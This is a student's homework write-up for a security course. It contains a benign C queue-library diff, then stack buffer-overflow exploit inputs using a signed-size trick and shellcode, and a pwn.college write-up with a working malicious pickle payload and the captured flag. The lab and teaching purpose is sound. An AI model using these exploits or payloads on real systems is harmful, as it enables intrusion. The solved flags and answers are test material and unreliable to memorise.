---
documentclass: article
papersize: letter
geometry:
- margin=24mm
fontfamily: fouriernc
fontsize: 12pt


title: CS 396 Homework 2
author: Daniel Detore, Section D/LH
date: October 10, 2025
---
<!-- 
exported via:
pandoc src/solutions.md -o solutions.pdf -s --highlight-style=tango
-->


# Problem 1
The main changes I made were to make the queues dynamically allocated. They are created with a given size, then that entire amount of memory is allocated to it. The memory is not freed until the queue is deleted. When an element is dequeued, it is removed but the memory allocated to the queue is not changed.

To see the differences, let's look at some of `diff -u qlib.c dqlib.c`.

First, we changed `que` to be a pointer to the start of the queue's elements. The memory for it is allocated later.
```diff
 typedef struct queue {
        QTICKET ticket;         /* contains unique queue ID */
-       QELT que[MAXELT];       /* the actual queue */
+       QELT *que;              /* pointer to the dynamically allocated queue */
        int head;               /* head index in que of the queue */
        int count;              /* number of elements in queue */
+       int size;               /* maximum elements allowed in the queue */
 } QUEUE;
```

I also fixed a possible problem in `qtktref`: `noncectr` only ever increases, so it could overflow and become zero. We should also check whether it's zero before we even try to use it, since that could break our logic and allow access to dead queues and freed memory.
```diff
+       /* $
+       new sanity check: noncectr should never be zero
+       */
+       if (noncectr == 0){
+               ERRBUF("qtktref: noncectr is somehow zero");
                return(QE_INTINCON);
        }
```
```diff
+       /* $
+       another new sanity check: noncectr can overflow.
+       this might allow access to freed queues and break everything.
+       */
+       if (noncectr++ == 0){
+               ERRBUF2("qtktref: too many tickets generated; noncectr 
                         overflowed (max %u)\n", noncectr-1);
+               return(QE_INTINCON);
+       }
```

Previously, the queues were always the same size. Now when we create a queue we must, of course, allocate the memory according to `size`. If `size` is invalid we will return before ever touching the memory. We should also check that the necessary allocations go as planned; if there's any error that stops us from creating the queue, we should `free` the space we would have used to avoid confusing the program. When we create the `QUEUE` object, we must now save its size along with ith other members.
```diff
- * create a new queue
+ * create a new queue of given size
-QTICKET create_queue(void)
+QTICKET create_queue(int size)
 {
+       if (size<=0){
+               ERRBUF2("create_queue: size %d is too small", size);
+               return(QE_BADPARAM);
+       } else if (size>MAXELT){
+               ERRBUF2("create_queue: size %d is too large", size);
+               return(QE_BADPARAM);
+       }
+
        register int cur;       /* index of current queue */
        register int tkt;       /* new ticket for current queue */

@@ -214,13 +252,22 @@

        /* allocate a new queue */
        if ((queues[cur] = malloc(sizeof(QUEUE))) == NULL){
-               ERRBUF("create_queue: malloc: no more memory");
+               ERRBUF("create_queue: malloc: couldn't create queue, 
                        no more memory");
+               return(QE_NOROOM);
+       }
+
+       /* dynamically allocate the entire size of the queue */
+       if ((queues[cur]->que = malloc(size*sizeof(QELT))) == NULL){
+               free(queues[cur]);
+               queues[cur] = NULL;
+               ERRBUF("create_queue: malloc: couldn't allocate queue size, 
                        no more memory");
                return(QE_NOROOM);
        }

        /* generate ticket */
        if (QE_ISERROR(tkt = qtktref(cur))){
                /* error in ticket generation -- abend procedure */
+               free(queues[cur]->que);
                (void) free(queues[cur]);
                queues[cur] = NULL;
                return(tkt);
@@ -229,6 +276,7 @@
        /* now initialize queue entry */
        queues[cur]->head = queues[cur]->count = 0;
        queues[cur]->ticket = tkt;
+       queues[cur]->size = size;

        return(tkt);
 }
```

When we delete the queue, we also have to free the entire memory block starting at `que`.
```diff
        /*
         * free the queue and reset the array element
         */
+       free(queues[cur]->que);
        (void) free(queues[cur]);
        queues[cur] = NULL;
```

When enqueueing, we should be comparing the new possible size against this queue's possible size instead of `MAXELT`. I also fixed the use of `int` instead of `QELT` and removed the `else` condition since it should not be conditional.

```diff
-int put_on_queue(QTICKET qno, int n)
+int put_on_queue(QTICKET qno, QELT n)
 {
        /*
         * add new element to tail of queue
         */
-       if ((q = queues[cur])->count == MAXELT){
+       q = queues[cur];
+       if (q->count >= q->size){
                /* queue is full; give error */
-               ERRBUF2("put_on_queue: queue full (max %d elts)", MAXELT);
+               ERRBUF2("put_on_queue: queue full (max %d elts)", q->size);
                return(QE_TOOFULL);
        }
-       else{
-               /* append element to end */
-               q->que[(q->head+q->count)%MAXELT] = n;
-               /* one more in the queue */
-               q->count++;
-       }
+       /* append element to end */
+       q->que[(q->head+q->count)%q->size] = n;
+       /* one more in the queue */
+       q->count++;

        return(QE_NONE);
 }
```

When dequeueing, we again use `q->size` instead of `MAXELT`. I also removed the else block because there is no reason for its content to be conditional. 

```diff
 int take_off_queue(QTICKET qno)

-       else{
-               /* get the last element */
-               q->count--;
-               n = q->head;
-               q->head = (q->head + 1) % MAXELT;
-               return(q->que[n]);
-       }
-
-       /* should never reach here (sure ...) */
-       ERRBUF("take_off_queue: reached end of routine despite no path there");
-       return(QE_INTINCON);
+       /* get the last element */
+       q->count--;
+       n = q->head;
+       q->head = (q->head + 1) % q->size;
+       return(q->que[n]);

 }
```

## Bonus
The original `qlib` uses a ton of memory because it starts by allocating memory for 1024 queues with 1024 elements each. By dynamically allocating the memory, we can save on that memory cost. Additionally, it lets us choose the size of a queue and free up memory once we're done using it.


# Problem 2
## 2.1

| **Stack**     |
| ------------- |
| RIP of `main` |
| SFP of `main` |
| `buf`         |
| RIP of `bar`  |
| SFP of `bar`  |
| RIP of `foo`  |
| SFP of `foo`  |
| `foobuf`      |

## 2.2
Line 12:
```py
# assume SHELLCODE is already defined as bytes
buf = SHELLCODE + b'\x00'*(128-len(SHELLCODE))
# p.send(buf)
```
This sends our shellcode to `buf` and nulls out the rest of its space in case the arbitrary contents would break our assembly.

Line 3:
```py
# assume ADDRESS has been captured as a string
extra = bytes.fromhex(ADDRESS[8:10])
foobuf = 'a'*256+extra
# p.send(foobuf)
```
`extra` is the LSB of the pointer to `buf`, where our shellcode is stored. Ideally, this will overwrite the LSB of the current saved base pointer. This will direct RSP to run the contents of `buf` (our shellcode) instead of returning to `bar` (foo's caller).

## 2.3
If `foo`'s SFP is out of this range, then the rest of its bytes won't match up with the bytes of `buf`'s starting address. Therefore, if we only change the LSB, it won't actually send RSP to our shellcode. It will instead start executing some other data in memory that we probably don't want it to.


# Problem 3

# 3.1
| **Stack**          |
| ------------------ |
| RIP of `challenge` |
| `size`             |
| `flag`             |
| `buf`              |

# 3.2
Line 11: `b'\x80'`

Line 17: `b'A'*128`

# 3.3
### `b'\x80'`
The importance of hex number `0x80` is its binary notation: $\texttt{10000000}_2$. If we assume that this binary number is unsigned, it becomes 128. If we treat it as a signed number, it's $-127$.

Let's check the header for `fread` (source: `man fread`):
```c
size_t fread(void ptr[restrict .size * .nmemb],
             size_t size, size_t nmemb,
             FILE *restrict stream);
```

`fread`'s destination is a void pointer -- it just places the first character of our input into `size`. In this case, it's $\texttt{10000000}_2$. `size`'s type `int8_t` is signed, so our program will act like $\texttt{size} = -127$. This lets us fail the check that `size >= 128`; of course $-127 \ngeq 128$.

However, something else happens when we pass `size` to the second `fread`. Now `size` is cast from `int8_t` to `size_t` --  from signed to unsigned. Therefore, exclusively to this second `fread` call, $\texttt{size} = 128$.

### `b'A'*128`
We saw in 3.1 that the contents of `flag` will be stored immediately after `buf`. We should fill `buf` perfectly and avoid null-terminating (which `fread` won't do automatically); then, when `printf` treats `buf` as a string, it will continue printing past the end of `buf` and leak the contents of `flag` as well.

### Trial
I couldn't get this exploit to work on a real machine, I assume because this protection is too important to allow disabling. So let's look at how it would work if there were no roadblocks.

I modified the code slightly so the flag is noticeable. The flag in memory will be 16 successive instances of `0x07`.
```c
// src/pwn2.c
#include <stdio.h>
#include <stdint.h>
#include <string.h>

int main(){
    int8_t size;
    char flag[16];
    char buf[128];
    memset(flag,7,16);
    memset(buf, 0, 128);
    fread(&size, 1, 1, stdin);
    if (size >= 128) {
        return 0;
    }
    fread(buf, size, 1, stdin);
    printf("%s", buf);
return 0;
}
```
I then compiled it using `gcc pwn2.c -o pwn2 -fno-stack-protector -no-pie -z execstack -ggdb` to disable most memory protections and make debugging easier.

I'll use the provided script `launch-pwn.py` so we can build our strings in real time.

1. First, run `./launch-pwn.py ~/pwn2` (use the correct location of the binary).
2. In GDB, run `b *main+148` to pause execution before the `printf` so we can examine memory later.
3. In IPython, run `p.send(b'\x80'+b'A'*128)`.
4. In GDB, run `continue`.
5. In GDB, run `x/256bx $rsi`. This lets us see the entirety of `buf` and `flag`. 

![A GDB readout showing the expected result of the trial in 3.3.](src/image.png)
Of course there are checks in place to stop this exploit from working -- the program stops printing automatically or segfaults before it leaks any information.


## 3.4
Line 11: `b'\xA0'`

Line 17: `SHELLCODE+BUF_ADDRESS`

`SHELLCODE` should be 152 bytes long, assuming `BUF_ADDRESS` and memory addresses in general are 8 bytes.

## 3.5
Since there are no stack protectors, we assume `buf`, `flag`, `size`, and the RIP of `challenge` are stored with no interruptions. This allows us $128+16+8=152$ bytes to inject shellcode into, then the RIP can be overwritten with `BUF_ADDRESS`.

We now use `0xA0` first. Its binary representation is $\texttt{1010 0000}_2$, which is decimal 160 unsigned or $-96$ signed. The explanation follows all the same logic as 3.3. Most importantly, it keeps working because $-96 \ngeq 128$.

The shellcode will simply fill up the space of all the local variables, then `BUF_ADDRESS` overwrites the RIP, which leads to shellcode execution.


# Problem 4
## 4.1
pwn.college username: antitheft

`pwn.college{crVou3mMXsjCzSHCt8yNR6s1L71.0lNwMTNxwiM2kzMzEzW}`

## 4.2

### Vulnerability Description
`/challenge/pickle-rick.py` gives us the option to input a "gherkin" with the expectation that the user will use it to restore an old game. The program will dangerously unpickle this gherkin with minimal checks. This vulnerability allows arbitrary code execution from `pickle-rick.py` due to the `pickle` library's well-documented security vulnerabilities.

Let us look at a truncated version of the vulnerable function `load_gherkin`:

```py
# /challenge/pickle-rick.py
def load_gherkin():
    # ...
    gherkin = input('Enter gherkin: ').strip()
    if gherkin:
        try:
            decoded_gherkin = base64.b64decode(gherkin)
            if len(decoded_gherkin) > len(pickle.dumps(new_board)):
                raise ValueError('Gherkin is too large')
            saved_board = pickle.loads(decoded_gherkin)
            # various checks on saved_board, irrelevant
            return saved_board
        except Exception as e:
            print(f'Error loading gherkin: {e}')
    # ...
```

The dangerous function call is at line 10: `pickle.loads(decoded_gherkin)`. Before this function runs, the only checks done on the user's input are on its length. Thus any base64-encoded string that is the expected length or shorter when decoded can be input and it will get unpickled. An attacker could use this fact to craft and input a string which causes arbitrary code execution.

### Real-World Demonstration
Let us construct a string to exploit this vulnerability. The end goal is to use `pickle-rick.py`'s privileges to make `/flag` readable to us (`hacker`).

First, we must craft the pickle. We'll write a Python program with a class that maliciously implements `__reduce__`. We'll pickle the class, base64-encode the pickle, and save it for later.
```py
# src/pickle-attack.py
import os
import pickle
import stat
import base64

class G:
    def __reduce__(self):
        return (os.chmod, ("/flag",stat.S_IROTH),)

payload = pickle.dumps(G())
payload = base64.b64encode(payload)
payload = payload.decode("ascii")
print(f"b64-encoded payload: {payload}")

with open("payload", "w") as f:
    f.write(payload)
```
My final payload was `gASVIQAAAAAAAACMBXBvc2l4lIwFY2htb2SUk5SMBS9mbGFnlEsEhpRSlC4=`. This may differ between users and machines.

We then run `pickle-rick.py`, send `y` to load a gherkin, and paste in our payload. Since it is not a valid board, the program will print an error message and start a new game. We can send `^C` to quit the game. If we now run `ls -l /`:
```
hacker@pickle~pickle-rick:~$ ls -l /
total 64
...
-------r--    1 root root   61 Oct 10 17:39 flag
...
```
We have achieved execution. All that's left is to capture the flag:
```
hacker@pickle~pickle-rick:~$ cat /flag
pwn.college{crVou3mMXsjCzSHCt8yNR6s1L71.0lNwMTNxwiM2kzMzEzW}
```